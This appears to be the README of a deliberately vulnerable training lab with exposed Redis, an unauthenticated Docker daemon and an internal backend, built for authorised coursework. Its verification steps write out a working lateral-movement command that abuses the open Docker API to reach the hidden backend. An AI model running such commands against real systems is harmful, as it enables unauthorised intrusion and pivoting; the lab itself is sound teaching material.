# Lab Environment

A reproducible, intentionally vulnerable target environment. It provisions, as
containers, three exposed services (Redis, a Docker daemon, and a Kubelet), an
internal backend that serves as a lateral-movement objective, and an attacker
container from which the tooling is run.

Warning: this environment is intentionally insecure and is intended solely for
authorized coursework in an isolated setting. It publishes no ports to the host.
Do not expose it to an external network.

## Requirements

- A Linux Docker engine: an Ubuntu VM with Docker installed, or Docker Desktop.
- Docker Engine and the Docker Compose plugin.
- Git.

Run the environment from the container host's local filesystem. Do not run it
from a VMware shared folder (`/mnt/hgfs`); bind mounts are unreliable there.

## Setup

Install Docker Engine and Compose (Ubuntu; skip if Docker Desktop is used):

```bash
sudo apt update
sudo apt install -y docker.io docker-compose-v2 git
sudo systemctl enable --now docker
sudo usermod -aG docker $USER
```

The group change applied by the final command takes effect only in a new login
session. Log out and back in, or reboot, then confirm access:

```bash
docker run --rm hello-world
```

## Running

```bash
cd environment
docker compose up -d --build
docker compose ps
```

The first build downloads the base images and may take several minutes. When it
completes, `docker compose ps` lists four services (`ocs-redis`, `ocs-dockerd`,
`ocs-backend`, `ocs-attacker`), all in the `Up` state.

## Architecture

```
frontend 172.30.0.0/24 (reachable by attacker)    internal 172.31.0.0/24
  attacker  172.30.0.100                             backend 172.31.0.30:8080
  redis     172.30.0.10:6379                          (not directly reachable)
  dockerd   172.30.0.20:2375 ── also on internal ──▶  bridge to backend
```

The attacker container reaches the exposed services but not the backend. The
Docker daemon is attached to both networks; compromising it provides the path to
the backend.

## Verification

Open a shell in the attacker container:

```bash
docker compose exec attacker bash
```

Run the following commands from that shell.

Redis, no authentication:

```bash
redis-cli -h 172.30.0.10 ping
redis-cli -h 172.30.0.10 info server
```

Docker daemon, no TLS and no authentication:

```bash
curl http://172.30.0.20:2375/version
```

Backend not directly reachable:

```bash
curl --max-time 5 http://172.31.0.30:8080/flag.txt
```

Lateral movement through the Docker daemon to the backend:

```bash
docker -H tcp://172.30.0.20:2375 run --rm --net=host alpine wget -qO- http://172.31.0.30:8080/flag.txt
```

The final command returns the backend flag, confirming the chain from an exposed
service to a host the attacker cannot reach directly.

## Teardown

```bash
docker compose down      # stop the environment
docker compose down -v   # stop and remove all state
```

## Kubelet target (optional)

The Kubelet (port 10250) requires a Kubernetes node and is provisioned
separately with `kind`. See `kubelet-stretch/kind-config.yaml`.

## Troubleshooting

| Symptom | Resolution |
|---|---|
| `permission denied ... /var/run/docker.sock` | The `docker` group is not applied to the current session. Run `newgrp docker`, or log out and back in. |
| `no configuration file provided: not found` | The working directory does not contain `docker-compose.yml`. Change into `environment/`. |
| `docker: command not found` in the attacker container | Rebuild with `docker compose up -d --build --force-recreate`. |
| `docker compose up` appears to hang | Base images are downloading. Wait for the command to return, then run `docker compose ps`. |

